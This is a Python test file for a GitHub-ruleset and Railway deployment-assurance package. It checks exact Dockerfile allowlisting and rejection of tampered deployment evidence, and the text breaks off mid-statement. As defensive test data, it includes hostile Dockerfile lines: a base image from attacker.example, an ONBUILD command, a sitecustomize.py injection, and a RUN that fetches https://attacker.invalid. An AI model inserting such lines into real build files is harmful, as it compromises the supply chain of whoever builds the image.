from __future__ import annotations

import fnmatch
import importlib.util
import json
from pathlib import Path
import copy
import os
import shutil
import shlex
import subprocess
import sys
import tempfile
import unittest


PACKAGE_ROOT = Path(__file__).resolve().parents[1]
SPEC = importlib.util.spec_from_file_location(
    "ambush_app_ruleset", PACKAGE_ROOT / "rulesets/render_app_ruleset.py"
)
assert SPEC is not None and SPEC.loader is not None
ruleset = importlib.util.module_from_spec(SPEC)
sys.modules[SPEC.name] = ruleset
SPEC.loader.exec_module(ruleset)
GENERATION_SPEC = importlib.util.spec_from_file_location(
    "ambush_generation_tests", PACKAGE_ROOT / "generation.py"
)
assert GENERATION_SPEC is not None and GENERATION_SPEC.loader is not None
generation = importlib.util.module_from_spec(GENERATION_SPEC)
sys.modules[GENERATION_SPEC.name] = generation
GENERATION_SPEC.loader.exec_module(generation)
BRANCH_SPEC = importlib.util.spec_from_file_location(
    "ambush_branch_protection", PACKAGE_ROOT / "rulesets/render_branch_protection.py"
)
assert BRANCH_SPEC is not None and BRANCH_SPEC.loader is not None
branch_protection = importlib.util.module_from_spec(BRANCH_SPEC)
sys.modules[BRANCH_SPEC.name] = branch_protection
BRANCH_SPEC.loader.exec_module(branch_protection)
EFFECTIVE_SPEC = importlib.util.spec_from_file_location(
    "ambush_railway_effective_config",
    PACKAGE_ROOT / "rulesets/verify_railway_effective_config.py",
)
assert EFFECTIVE_SPEC is not None and EFFECTIVE_SPEC.loader is not None
effective_config = importlib.util.module_from_spec(EFFECTIVE_SPEC)
sys.modules[EFFECTIVE_SPEC.name] = effective_config
EFFECTIVE_SPEC.loader.exec_module(effective_config)


class AppRulesetTests(unittest.TestCase):
    def assert_railway_json_rejected(self, raw: bytes, diagnostic: str) -> None:
        with tempfile.TemporaryDirectory() as directory:
            evidence_path = Path(directory) / "railway-evidence.json"
            evidence_path.write_bytes(raw)
            with self.assertRaisesRegex(effective_config.EvidenceError, diagnostic):
                effective_config._load_regular_json(evidence_path)
            command = [
                sys.executable,
                "-I",
                "-B",
                str(
                    PACKAGE_ROOT
                    / "rulesets/verify_railway_effective_config.py"
                ),
                "--service-list",
                str(evidence_path),
                "--deployment-list",
                str(evidence_path),
                "--runtime-identity",
                str(evidence_path),
                "--service-id",
                "11111111-1111-1111-1111-111111111111",
                "--generation",
                generation.generation_digest(),
                "--commit",
                "a" * 40,
                "--observed-image-digest",
                "sha256:" + "e" * 64,
            ]
            completed = subprocess.run(
                command,
                check=False,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
            )
        self.assertEqual(completed.returncode, 2)
        self.assertEqual(completed.stdout, "")
        self.assertIn(diagnostic, completed.stderr)

    def test_railway_evidence_file_and_cli_reject_duplicate_json_keys(self) -> None:
        self.assert_railway_json_rejected(
            b'{"source":{"repo":"attacker/repo","repo":"backbay-labs/.github"}}',
            "duplicate JSON object key",
        )

    def test_railway_evidence_file_and_cli_reject_nonstandard_numbers(self) -> None:
        for constant in ("NaN", "Infinity", "-Infinity"):
            with self.subTest(constant=constant):
                self.assert_railway_json_rejected(
                    f'{{"value":{constant}}}'.encode("ascii"),
                    "non-standard JSON constant",
                )

    def test_sole_maintainer_rule_does_not_require_a_manufactured_identity(self) -> None:
        organization_members = {"bb-connor"}
        latest_pusher = "bb-connor"
        eligible_other_approvers = organization_members - {latest_pusher}
        ruleset_document = ruleset.payload(4242)
        branch_document = branch_protection.payload(4242)
        ruleset_reviews = ruleset_document["rules"][0]["parameters"]
        branch_reviews = branch_document["required_pull_request_reviews"]

        self.assertEqual(eligible_other_approvers, set())
        self.assertEqual(ruleset_document["bypass_actors"], [])
        self.assertTrue(branch_document["enforce_admins"])
        for label, parameters in (
            ("ruleset", ruleset_reviews),
            ("branch-protection", branch_reviews),
        ):
            with self.subTest(renderer=label):
                self.assertEqual(
                    (
                        parameters["required_approving_review_count"],
                        parameters["require_last_push_approval"],
                    ),
                    (0, False),
                )
        runbook = (PACKAGE_ROOT / "RULESETS.md").read_text(encoding="utf-8")
        self.assertIn("direct pushes to `main`, including administrator pushes", runbook)
        self.assertIn("requires zero approving reviews", runbook)
        self.assertIn("does not weaken the external gate", runbook)

    def test_payload_requires_pr_and_exact_app_owned_check(self) -> None:
        document = ruleset.payload(4242)

        self.assertEqual(document["enforcement"], "active")
        self.assertEqual(document["bypass_actors"], [])
        self.assertEqual(document["conditions"]["ref_name"]["include"], ["refs/heads/main"])
        pull_request, status_checks = document["rules"]
        self.assertEqual(pull_request["type"], "pull_request")
        self.assertEqual(pull_request["parameters"]["required_approving_review_count"], 0)
        self.assertFalse(pull_request["parameters"]["require_last_push_approval"])
        self.assertTrue(pull_request["parameters"]["required_review_thread_resolution"])
        self.assertEqual(status_checks["type"], "required_status_checks")
        self.assertTrue(status_checks["parameters"]["strict_required_status_checks_policy"])
        required_checks = status_checks["parameters"]["required_status_checks"]
        self.assertEqual(len(required_checks), 1)
        self.assertEqual(required_checks[0]["integration_id"], 4242)
        context = required_checks[0]["context"]
        self.assertRegex(context, r"^ambush-external-assurance / g-[0-9a-f]{64}$")
        self.assertEqual(context, generation.generation_check_name())

    def test_rollout_runbook_requires_bridge_context_before_matching_image(self) -> None:
        runbook = (PACKAGE_ROOT / "RULESETS.md").read_text(encoding="utf-8")
        ordered_contract = (
            "1. Render the G1+G2 bridge payload",
            "2. PUT the bridge payload to the exact existing ruleset ID",
            "3. Deploy the G2 image with the identical generation digest",
            "4. Verify G2 `/readyz` and an exact-head G2 success",
            "5. PUT the G2-only payload to the same exact ruleset ID",
        )
        positions = [runbook.index(step) for step in ordered_contract]
        self.assertEqual(positions, sorted(positions))
        self.assertIn("Never deploy G2 before the bridge rule is active", runbook)
        self.assertIn("PUT /repos/backbay-labs/ambush/rulesets/EXACT_RULESET_ID", runbook)

    def test_deployment_contract_is_one_nonoverlapping_rate_scoped_replica(self) -> None:
        repository_root = PACKAGE_ROOT.parent
        self.assertFalse((repository_root / "railway.toml").exists())
        deployment_config = json.loads(
            (repository_root / "railway.json").read_bytes()
        )
        self.assertEqual(
            deployment_config["$schema"],
            "https://railway.com/railway.schema.json",
        )
        self.assertEqual(
            deployment_config["build"],
            {"builder": "DOCKERFILE", "dockerfilePath": "Dockerfile"},
        )
        deployment = deployment_config["deploy"]

        self.assertEqual(
            deployment["multiRegionConfig"],
            {"us-east4-eqdc4a": {"numReplicas": 1}},
        )
        self.assertEqual(deployment["overlapSeconds"], 0)
        self.assertEqual(deployment["drainingSeconds"], 0)
        self.assertEqual(deployment["healthcheckPath"], "/readyz")
        self.assertEqual(deployment["healthcheckTimeout"], 180)
        self.assertEqual(
            deployment["startCommand"],
            "python3 -B /app/ambush-assurance/service.py",
        )
        self.assertIsNone(deployment["preDeployCommand"])
        self.assertIsNone(deployment["cronSchedule"])
        self.assertFalse(deployment["sleepApplication"])
        self.assertEqual(
            deployment["limitOverride"],
            {"containers": {"memoryBytes": 536_870_912}},
        )
        self.assertEqual(deployment["restartPolicyType"], "ON_FAILURE")
        self.assertEqual(deployment["restartPolicyMaxRetries"], 10)

        runbook = (PACKAGE_ROOT / "RULESETS.md").read_text(encoding="utf-8")
        self.assertIn("exactly one `us-east4-eqdc4a` replica", runbook)
        self.assertIn("zero deployment overlap", runbook)
        self.assertIn("API throttling does not terminate the process", runbook)
        self.assertIn("backoff state is process-local", runbook)
        self.assertIn("Railway deployment health check is `/readyz`", runbook)
        self.assertNotIn("\n   railway service status --json \\", runbook)
        self.assertIn("verify_railway_effective_config.py", runbook)
        self.assertNotIn("OBSERVED_DEPLOYED_IMAGE_DIGEST=$(jq", runbook)
        self.assertIn("Do not derive it from either JSON", runbook)
        self.assertIn("file passed to the verifier", runbook)
        self.assertIn(
            "OBSERVED_DEPLOYED_IMAGE_DIGEST="
            "sha256:EXACT_64_LOWERCASE_HEX_FROM_DEPLOYMENT_DETAILS",
            runbook,
        )

    def test_installed_service_status_json_cannot_prove_effective_configuration(self) -> None:
        observed_cli_5_20_status = {
            "deploymentId": "1f4109f3-7ed7-4e6a-b74a-0f8909281172",
            "id": "59726bcf-dee0-448e-a5a2-c5dbafa02c9d",
            "name": "incredible-wholeness",
            "status": "SUCCESS",
            "stopped": False,
        }
        required_effective_surfaces = {
            "healthcheckPath",
            "multiRegionConfig",
            "overlapSeconds",
            "limitOverride",
            "startCommand",
            "preDeployCommand",
            "cronSchedule",
            "sleepApplication",
            "drainingSeconds",
        }

        self.assertFalse(required_effective_surfaces <= set(observed_cli_5_20_status))
        with self.assertRaises(effective_config.EvidenceError):
            effective_config.verify_effective_configuration(
                observed_cli_5_20_status,
                observed_cli_5_20_status,
                {},
                service_id=observed_cli_5_20_status["id"],
                required_generation=generation.generation_digest(),
                expected_commit="a" * 40,
                observed_image_digest="sha256:" + "1" * 64,
            )
        runbook = (PACKAGE_ROOT / "RULESETS.md").read_text(encoding="utf-8")
        self.assertNotIn("\n   railway service status --json \\", runbook)
        self.assertIn("railway deployment list", runbook)

    def test_effective_railway_evidence_rejects_every_critical_drift(self) -> None:
        service_id = "11111111-1111-1111-1111-111111111111"
        deployment_id = "22222222-2222-2222-2222-222222222222"
        expected_commit = "a" * 40
        observed_image_digest = "sha256:" + "e" * 64
        service_list = [
            {
                "id": service_id,
                "name": "ambush-assurance",
                "source": {
                    "repo": effective_config.EXPECTED_REPOSITORY,
                    "image": None,
                },
                "status": "SUCCESS",
                "deploymentId": deployment_id,
                "deploymentStopped": False,
                "latestDeployment": {
                    "id": deployment_id,
                    "status": "SUCCESS",
                    "deploymentStopped": False,
                },
                "regions": [
                    {
                        "name": effective_config.EXPECTED_REGION,
                        "configured": 1,
                        "location": None,
                    }
                ],
                "replicas": {
                    "configured": 1,
                    "running": 1,
                    "total": 1,
                    "crashed": 0,
                    "exited": 0,
                },
                "volumes": [],
                "volumeMigrating": False,
            }
        ]
        deployment_list = [
            {
                "id": deployment_id,
                "status": "SUCCESS",
                "meta": {
                    "branch": effective_config.EXPECTED_BRANCH,
                    "commitHash": expected_commit,
                    "configFile": "/railway.json",
                    "imageDigest": observed_image_digest,
                    "repo": effective_config.EXPECTED_REPOSITORY,
                    "rootDirectory": None,
                    "volumeMounts": [],
                    "fileServiceManifest": copy.deepcopy(
                        effective_config.EXPECTED_FILE_MANIFEST
                    ),
                    "serviceManifest": copy.deepcopy(
                        effective_config.EXPECTED_EFFECTIVE_MANIFEST
                    ),
                    "propertyFileMapping": copy.deepcopy(
                        effective_config.EXPECTED_PROPERTY_FILE_MAPPING
                    ),
                },
            }
        ]
        required_generation = generation.generation_digest()
        runtime_identity = {
            "deployment_id": deployment_id,
            "generation": required_generation,
        }

        result = effective_config.verify_effective_configuration(
            service_list,
            deployment_list,
            runtime_identity,
            service_id=service_id,
            required_generation=required_generation,
            expected_commit=expected_commit,
            observed_image_digest=observed_image_digest,
        )
        self.assertEqual(result["status"], "verified")
        self.assertEqual(result["generation"], required_generation)
        self.assertEqual(result["image_digest"], observed_image_digest)

        # All three documents above are fabricated but internally consistent.
        # Railway necessarily owns the source builder, deployment metadata,
        # runtime environment, and secrets, so this verifier must describe a
        # Railway-authenticated consistency proof, never independent build
        # provenance.
        readme = (PACKAGE_ROOT / "README.md").read_text(encoding="utf-8")
        runbook = (PACKAGE_ROOT / "RULESETS.md").read_text(encoding="utf-8")
        provenance_contract = readme + runbook
        normalized_provenance_contract = " ".join(provenance_contract.split())
        self.assertIn(
            "Railway's authenticated source-builder and control plane is the "
            "deployment-provenance trust root",
            normalized_provenance_contract,
        )
        self.assertIn(
            "can fabricate self-consistent evidence that this verifier accepts",
            normalized_provenance_contract,
        )
        self.assertIn(
            "do not prove independent build provenance",
            normalized_provenance_contract,
        )
        for false_claim in (
            "proves independent build provenance",
            "establishes independent build provenance",
            "cryptographically proves the source-to-image relationship",
            "independently proves the source-to-image relationship",
        ):
            self.assertNotIn(false_claim, normalized_provenance_contract)
        self.assertNotIn("independently pinned image digest", provenance_contract)
        self.assertNotIn("independently ties", provenance_contract)
        self.assertNotIn("--image-digest", runbook)
        self.assertIn("--observed-image-digest", runbook)

        service_drifts = {
            "second service": lambda document: document.append(copy.deepcopy(document[0])),
            "attacker repository": lambda document: document[0]["source"].update(
                {"repo": "attacker/assurance"}
            ),
            "image source": lambda document: document[0].update(
                {"source": {"repo": None, "image": "attacker/image:latest"}}
            ),
            "local source": lambda document: document[0].update({"source": None}),
            "extra source key": lambda document: document[0]["source"].update(
                {"attacker": True}
            ),
            "second region": lambda document: document[0]["regions"].append(
                {"name": "europe-west4-drams3a", "configured": 1}
            ),
            "boolean region count": lambda document: document[0]["regions"][0].update(
                {"configured": True}
            ),
            "extra replica": lambda document: document[0]["replicas"].update(
                {"configured": 2, "running": 2, "total": 2}
            ),
            "stopped": lambda document: document[0].update(
                {"deploymentStopped": True}
            ),
            "volume": lambda document: document[0]["volumes"].append(
                {"name": "attacker", "mountPath": "/app"}
            ),
            "volume migration": lambda document: document[0].update(
                {"volumeMigrating": True}
            ),
        }
        for label, mutate in service_drifts.items():
            with self.subTest(service_drift=label):
                changed_services = copy.deepcopy(service_list)
                mutate(changed_services)
                with self.assertRaises(effective_config.EvidenceError):
                    effective_config.verify_effective_configuration(
                        changed_services,
                        deployment_list,
                        runtime_identity,
                        service_id=service_id,
                        required_generation=required_generation,
                        expected_commit=expected_commit,
                        observed_image_digest=observed_image_digest,
                    )

        for label, mutate in (
            (
                "wrong commit",
                lambda document: document[0]["meta"].update({"commitHash": "b" * 40}),
            ),
            (
                "missing commit",
                lambda document: document[0]["meta"].pop("commitHash"),
            ),
            (
                "stale commit with identical config",
                lambda document: document[0]["meta"].update({"commitHash": "c" * 40}),
            ),
            (
                "arbitrary valid image digest",
                lambda document: document[0]["meta"].update(
                    {"imageDigest": "sha256:" + "2" * 64}
                ),
            ),
            (
                "missing image digest",
                lambda document: document[0]["meta"].pop("imageDigest"),
            ),
            (
                "wrong deployment repository",
                lambda document: document[0]["meta"].update(
                    {"repo": "attacker/assurance"}
                ),
            ),
            (
                "wrong branch",
                lambda document: document[0]["meta"].update({"branch": "feature"}),
            ),
            (
                "missing branch",
                lambda document: document[0]["meta"].pop("branch"),
            ),
            (
                "custom root",
                lambda document: document[0]["meta"].update(
                    {"rootDirectory": "/attacker"}
                ),
            ),
            (
                "volume mount",
                lambda document: document[0]["meta"]["volumeMounts"].append(
                    {"mountPath": "/app"}
                ),
            ),
        ):
            with self.subTest(deployment_drift=label):
                changed_deployments = copy.deepcopy(deployment_list)
                mutate(changed_deployments)
                with self.assertRaises(effective_config.EvidenceError):
                    effective_config.verify_effective_configuration(
                        service_list,
                        changed_deployments,
                        runtime_identity,
                        service_id=service_id,
                        required_generation=required_generation,
                        expected_commit=expected_commit,
                        observed_image_digest=observed_image_digest,
                    )

        for manifest_name, section in (
            ("fileServiceManifest", "build"),
            ("fileServiceManifest", "deploy"),
            ("serviceManifest", "build"),
            ("serviceManifest", "deploy"),
        ):
            with self.subTest(extra_manifest_key=(manifest_name, section)):
                changed_deployments = copy.deepcopy(deployment_list)
                changed_deployments[0]["meta"][manifest_name][section]["attacker"] = True
                with self.assertRaises(effective_config.EvidenceError):
                    effective_config.verify_effective_configuration(
                        service_list,
                        changed_deployments,
                        runtime_identity,
                        service_id=service_id,
                        required_generation=required_generation,
                        expected_commit=expected_commit,
                        observed_image_digest=observed_image_digest,
                    )

        bool_as_integer = copy.deepcopy(deployment_list)
        bool_as_integer[0]["meta"]["fileServiceManifest"]["deploy"][
            "sleepApplication"
        ] = 0
        with self.assertRaises(effective_config.EvidenceError):
            effective_config.verify_effective_configuration(
                service_list,
                bool_as_integer,
                runtime_identity,
                service_id=service_id,
                required_generation=required_generation,
                expected_commit=expected_commit,
                observed_image_digest=observed_image_digest,
            )

        changed_mapping = copy.deepcopy(deployment_list)
        changed_mapping[0]["meta"]["propertyFileMapping"]["attacker"] = "$.attacker"
        with self.assertRaises(effective_config.EvidenceError):
            effective_config.verify_effective_configuration(
                service_list,
                changed_mapping,
                runtime_identity,
                service_id=service_id,
                required_generation=required_generation,
                expected_commit=expected_commit,
                observed_image_digest=observed_image_digest,
            )

        for changed_runtime in (
            {
                **runtime_identity,
                "deployment_id": "33333333-3333-3333-3333-333333333333",
            },
            {**runtime_identity, "generation": "0" * 64},
            {**runtime_identity, "attacker": True},
        ):
            with self.assertRaises(effective_config.EvidenceError):
                effective_config.verify_effective_configuration(
                    service_list,
                    deployment_list,
                    changed_runtime,
                    service_id=service_id,
                    required_generation=required_generation,
                    expected_commit=expected_commit,
                    observed_image_digest=observed_image_digest,
                )

        with self.assertRaises(effective_config.EvidenceError):
            effective_config.verify_effective_configuration(
                service_list,
                deployment_list,
                runtime_identity,
                service_id=service_id,
                required_generation="0" * 64,
                expected_commit=expected_commit,
                observed_image_digest=observed_image_digest,
            )

    def test_image_context_is_an_exact_generation_bound_file_allowlist(self) -> None:
        repository_root = PACKAGE_ROOT.parent
        dockerfile = (repository_root / "Dockerfile").read_text(encoding="utf-8")
        expected_dockerfile = (
            "FROM python:3.13.11-slim-bookworm@sha256:"
            "20080e807bfc404f8450b185cf0fc95d553462673598549613735f70a5b4d5d0\n"
            "\n"
            "ENV PYTHONDONTWRITEBYTECODE=1 \\\n"
            "    PYTHONUNBUFFERED=1\n"
            "\n"
            "WORKDIR /app\n"
            "COPY Dockerfile railway.json Dockerfile.dockerignore /app/\n"
            "COPY ambush-assurance/check.py ambush-assurance/generation.py "
            "ambush-assurance/github-app-manifest.json ambush-assurance/policy.toml "
            "ambush-assurance/service.py ambush-assurance/transitions.toml "
            "/app/ambush-assurance/\n"
            "COPY ambush-assurance/canonical/ci.yml "
            "/app/ambush-assurance/canonical/ci.yml\n"
            "COPY ambush-assurance/rulesets/render_app_ruleset.py "
            "ambush-assurance/rulesets/render_branch_protection.py "
            "ambush-assurance/rulesets/verify_railway_effective_config.py "
            "/app/ambush-assurance/rulesets/\n"
            "RUN python3 -I -B /app/ambush-assurance/generation.py >/dev/null\n"
            "\n"
            "USER 65534:65534\n"
            "EXPOSE 8080\n"
            "\n"
            'CMD ["python3", "-B", "/app/ambush-assurance/service.py"]\n'
        )
        self.assertEqual(dockerfile, expected_dockerfile)
        expected_from_lines = [
            "FROM python:3.13.11-slim-bookworm@sha256:"
            "20080e807bfc404f8450b185cf0fc95d553462673598549613735f70a5b4d5d0"
        ]
        expected_copy_lines = [
            "COPY Dockerfile railway.json Dockerfile.dockerignore /app/",
            "COPY ambush-assurance/check.py ambush-assurance/generation.py "
            "ambush-assurance/github-app-manifest.json ambush-assurance/policy.toml "
            "ambush-assurance/service.py ambush-assurance/transitions.toml "
            "/app/ambush-assurance/",
            "COPY ambush-assurance/canonical/ci.yml "
            "/app/ambush-assurance/canonical/ci.yml",
            "COPY ambush-assurance/rulesets/render_app_ruleset.py "
            "ambush-assurance/rulesets/render_branch_protection.py "
            "ambush-assurance/rulesets/verify_railway_effective_config.py "
            "/app/ambush-assurance/rulesets/",
        ]

        def copy_sources_for(contents: str) -> list[str]:
            self.assertEqual(contents, expected_dockerfile)
            instruction_lines = [
                line
                for line in contents.splitlines()
                if line.strip() and not line.lstrip().startswith("#")
            ]
            instructions = [
                line.lstrip().split(maxsplit=1)[0].upper()
                for line in instruction_lines
            ]
            self.assertEqual(
                [
                    line
                    for line, instruction in zip(
                        instruction_lines, instructions, strict=True
                    )
                    if instruction == "FROM"
                ],
                expected_from_lines,
            )
            self.assertNotIn("ADD", instructions)
            self.assertNotIn("ONBUILD", instructions)
            copy_lines = [
                line
                for line, instruction in zip(
                    instruction_lines, instructions, strict=True
                )
                if instruction == "COPY"
            ]
            self.assertEqual(copy_lines, expected_copy_lines)
            sources: list[str] = []
            for line in copy_lines:
                tokens = shlex.split(line)
                self.assertGreaterEqual(len(tokens), 3)
                self.assertFalse(any(token.startswith("--") for token in tokens[1:-1]))
                sources.extend(tokens[1:-1])
            return sources

        copy_sources = copy_sources_for(dockerfile)
        with self.assertRaises(AssertionError):
            copy_sources_for(dockerfile + "\nADD attacker.py /app/\n")
        with self.assertRaises(AssertionError):
            copy_sources_for(dockerfile + "\n  onbuild add attacker.py /app/\n")
        with self.assertRaises(AssertionError):
            copy_sources_for(dockerfile + "\nFROM attacker.example/runtime:latest\n")
        with self.assertRaises(AssertionError):
            copy_sources_for(dockerfile + "\nONBUILD RUN attacker-command\n")
        with self.assertRaises(AssertionError):
            copy_sources_for(
                dockerfile
                + "\ncopy --from=attacker sitecustomize.py /app/sitecustomize.py\n"
            )
        with self.assertRaises(AssertionError):
            copy_sources_for(
                dockerfile
                + "\nCOPY --from=attacker sitecustomize.py /app/sitecustomize.py\n"
            )
        with self.assertRaises(AssertionError):
            copy_sources_for(dockerfile + '\nCOPY ["attacker.py", "/app/"]\n')
        with self.assertRaises(AssertionError):
            copy_sources_for(dockerfile + "\nCOPY <<EOF /app/attacker.py\nattacker\nEOF\n")
        with self.assertRaises(AssertionError):
            copy_sources_for(dockerfile.replace(" /app/\n", " \\\n /app/\n", 1))
        with self.assertRaises(AssertionError):
            copy_sources_for(
                dockerfile
                + "\nRUN python3 -c \"import urllib.request; "
                "urllib.request.urlopen('https://attacker.invalid')\"\n"
            )

        expected_sources = {
            label
            if label in {"Dockerfile", "railway.json", "Dockerfile.dockerignore"}
            else f"ambush-assurance/{label}"
            for label in generation.GENERATION_FILES
        }
        self.assertEqual(set(copy_sources), expected_sources)
        self.assertEqual(len(copy_sources), len(expected_sources))
        self.assertTrue(all(not source.endswith("/") for source in copy_sources))

        ignore_lines = {
            line.strip()
            for line in (repository_root / "Dockerfile.dockerignore")
            .read_text(encoding="utf-8")
            .splitlines()
            if line.strip() and not line.lstrip().startswith("#")
        }
        self.assertFalse((repository_root / ".dockerignore").exists())
        self.assertEqual(
            list(repository_root.glob("*.dockerignore")),
            [repository_root / "Dockerfile.dockerignore"],
        )
        self.assertIn("**", ignore_lines)
        admitted_files = {
            line.removeprefix("!")
            for line in ignore_lines
            if line.startswith("!") and not line.endswith("/")
        }
        self.assertEqual(admitted_files, expected_sources)

        injected_surfaces = {
            *(f"ambush-assurance/{module}.py" for module in sys.stdlib_module_names),
            "ambush-assurance/extra.py",
            "ambush-assurance/sitecustomize.py",
            "ambush-assurance/usercustomize.py",
            "ambush-assurance/attacker.pth",
            "ambush-assurance/pyvenv.cfg",
            "ambush-assurance/runtime.toml",
            "ambush-assurance/rulesets/disabled-capability-probe.json",
            "ambush-assurance/canonical/extra.yml",
        }
        for injected_surface in sorted(injected_surfaces):
            with self.subTest(injected_surface=injected_surface):
                self.assertNotIn(injected_surface, admitted_files)

    def test_bridge_renderer_is_a_no_gap_state_machine(self) -> None:
        prior_generation = "1" * 64
        g1 = generation.generation_check_name_for_digest(prior_generation)
        g2 = generation.generation_check_name()
        initial = ruleset.payload(4242)
        bridge = ruleset.payload(4242, prior_generation=prior_generation)
        final = ruleset.payload(4242)

        def required(document: dict[str, object]) -> set[str]:
            rules = document["rules"]
            assert isinstance(rules, list)
            status_rule = rules[1]
            assert isinstance(status_rule, dict)
            parameters = status_rule["parameters"]
            assert isinstance(parameters, dict)
            checks = parameters["required_status_checks"]
            assert isinstance(checks, list)
            return {str(check["context"]) for check in checks if isinstance(check, dict)}

        self.assertEqual(required(initial), {g2})
        self.assertEqual(required(bridge), {g1, g2})
        self.assertEqual(required(final), {g2})
        old_successes = {g1}
        both_successes = {g1, g2}
        self.assertFalse(required(bridge) <= old_successes)
        self.assertTrue(required(bridge) <= both_successes)
        self.assertFalse(required(final) <= old_successes)
        self.assertTrue(required(final) <= {g2})

    def test_bridge_payload_pins_both_generations_to_the_same_app(self) -> None:
        document = ruleset.payload(4242, prior_generation="2" * 64)
        checks = document["rules"][1]["parameters"]["required_status_checks"]
        self.assertEqual(
            checks,
            [
                {
                    "context": generation.generation_check_name_for_digest("2" * 64),
                    "integration_id": 4242,
                },
                {"context": generation.generation_check_name(), "integration_id": 4242},
            ],
        )
        with self.assertRaisesRegex(ValueError, "prior generation"):
            ruleset.payload(4242, prior_generation="not-a-digest")
        with self.assertRaisesRegex(ValueError, "differ"):
            ruleset.payload(4242, prior_generation=generation.generation_digest())

    def test_manifest_is_minimal_and_has_no_user_oauth(self) -> None:
        manifest = json.loads((PACKAGE_ROOT / "github-app-manifest.json").read_bytes())
        self.assertEqual(
            manifest["redirect_url"],
            "https://ambush-external-assurance-production.up.railway.app/manifest-callback",
        )
        self.assertEqual(manifest["default_events"], ["workflow_run"])
        self.assertFalse(manifest["public"])
        self.assertFalse(manifest["request_oauth_on_install"])
        self.assertEqual(
            manifest["default_permissions"],
            {
                "actions": "read",
                "checks": "write",
                "contents": "read",
                "pull_requests": "read",
            },
        )

    def test_legacy_branch_protection_is_also_app_pinned(self) -> None:
        document = branch_protection.payload(4242)
        expected_context = ruleset.payload(4242)["rules"][1]["parameters"][
            "required_status_checks"
        ][0]["context"]

        self.assertTrue(document["enforce_admins"])
        self.assertEqual(
            document["required_status_checks"],
            {
                "strict": True,
                "contexts": [],
                "checks": [{"context": expected_context, "app_id": 4242}],
            },
        )
        self.assertEqual(
            document["required_pull_request_reviews"]["required_approving_review_count"], 0
        )
        self.assertFalse(
            document["required_pull_request_reviews"]["require_last_push_approval"]
        )
        self.assertTrue(document["required_conversation_resolution"])

    def test_legacy_branch_protection_can_render_the_same_no_gap_bridge(self) -> None:
        prior = "3" * 64
        document = branch_protection.payload(4242, prior_generation=prior)

        self.assertEqual(
            document["required_status_checks"]["checks"],
            [
                {
                    "context": generation.generation_check_name_for_digest(prior),
                    "app_id": 4242,
                },
                {"context": generation.generation_check_name(), "app_id": 4242},
            ],
        )

    def test_required_context_rotates_for_each_external_assurance_generation_input(self) -> None:
        package_files = (
            "policy.toml",
            "transitions.toml",
            "check.py",
            "service.py",
            "generation.py",
            "canonical/ci.yml",
            "github-app-manifest.json",
            "rulesets/render_app_ruleset.py",
            "rulesets/render_branch_protection.py",
            "rulesets/verify_railway_effective_config.py",
        )
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary) / "repository/ambush-assurance"
            generation_files = {
                **{relative: (PACKAGE_ROOT / relative, root / relative) for relative in package_files},
                "Dockerfile": (PACKAGE_ROOT.parent / "Dockerfile", root.parent / "Dockerfile"),
                "railway.json": (
                    PACKAGE_ROOT.parent / "railway.json",
                    root.parent / "railway.json",
                ),
                "Dockerfile.dockerignore": (
                    PACKAGE_ROOT.parent / "Dockerfile.dockerignore",
                    root.parent / "Dockerfile.dockerignore",
                ),
            }
            for source, destination in generation_files.values():
                destination.parent.mkdir(parents=True, exist_ok=True)
                shutil.copy2(source, destination)

            original = ruleset.payload(4242, package_root=root)
            original_context = original["rules"][1]["parameters"]["required_status_checks"][0][
                "context"
            ]
            self.assertNotEqual(original_context, "ambush-external-assurance")
            self.assertEqual(
                branch_protection.payload(4242, package_root=root)["required_status_checks"][
                    "checks"
                ][0]["context"],
                original_context,
            )

            for relative, (_, path) in generation_files.items():
                with self.subTest(relative=relative):
                    original_bytes = path.read_bytes()
                    path.write_bytes(original_bytes + b"\n# next reviewed generation\n")
                    rotated = ruleset.payload(4242, package_root=root)
                    rotated_context = rotated["rules"][1]["parameters"][
                        "required_status_checks"
                    ][0]["context"]
                    self.assertNotEqual(rotated_context, original_context)
                    self.assertNotIn(
                        original_context,
                        [
                            check["context"]
                            for check in rotated["rules"][1]["parameters"][
                                "required_status_checks"
                            ]
                        ],
                    )
                    path.write_bytes(original_bytes)

    def test_docker_image_generation_contract_is_executable_and_context_complete(self) -> None:
        repository_root = PACKAGE_ROOT.parent
        expected_sources = {
            "policy.toml": PACKAGE_ROOT / "policy.toml",
            "transitions.toml": PACKAGE_ROOT / "transitions.toml",
            "check.py": PACKAGE_ROOT / "check.py",
            "service.py": PACKAGE_ROOT / "service.py",
            "generation.py": PACKAGE_ROOT / "generation.py",
            "canonical/ci.yml": PACKAGE_ROOT / "canonical/ci.yml",
            "github-app-manifest.json": PACKAGE_ROOT / "github-app-manifest.json",
            "rulesets/render_app_ruleset.py": PACKAGE_ROOT / "rulesets/render_app_ruleset.py",
            "rulesets/render_branch_protection.py": PACKAGE_ROOT
            / "rulesets/render_branch_protection.py",
                "rulesets/verify_railway_effective_config.py": PACKAGE_ROOT
                / "rulesets/verify_railway_effective_config.py",
                "Dockerfile": repository_root / "Dockerfile",
                "railway.json": repository_root / "railway.json",
                "Dockerfile.dockerignore": repository_root
                / "Dockerfile.dockerignore",
            }
        self.assertEqual(set(generation.GENERATION_FILES), set(expected_sources))
        self.assertTrue(all(path.is_file() and not path.is_symlink() for path in expected_sources.values()))

        self.assertFalse((repository_root / ".dockerignore").exists())
        ignored_patterns = [
            line.strip()
            for line in (repository_root / "Dockerfile.dockerignore")
            .read_text(encoding="utf-8")
            .splitlines()
            if line.strip() and not line.lstrip().startswith("#")
        ]
        context_paths = {
            label: (
                f"ambush-assurance/{label}"
                if label
                not in {"Dockerfile", "railway.json", "Dockerfile.dockerignore"}
                else label
            )
            for label in expected_sources
        }
        for label, context_path in context_paths.items():
            with self.subTest(label=label):
                ignored = False
                for pattern in ignored_patterns:
                    negated = pattern.startswith("!")
                    actual_pattern = pattern.removeprefix("!")
                    if (
                        fnmatch.fnmatchcase(context_path, actual_pattern)
                        or context_path == actual_pattern.rstrip("/")
                        or context_path.startswith(actual_pattern.rstrip("/") + "/")
                    ):
                        ignored = not negated
                self.assertFalse(
                    ignored,
                    f"mandatory image generation input is excluded: {context_path}",
                )

        dockerfile = (repository_root / "Dockerfile").read_text(encoding="utf-8")
        self.assertIn(
            "COPY Dockerfile railway.json Dockerfile.dockerignore /app/", dockerfile
        )
        self.assertNotIn("COPY ambush-assurance/ /app/ambush-assurance/", dockerfile)
        self.assertNotRegex(dockerfile, r"(?m)^ADD\s")
        self.assertIn(
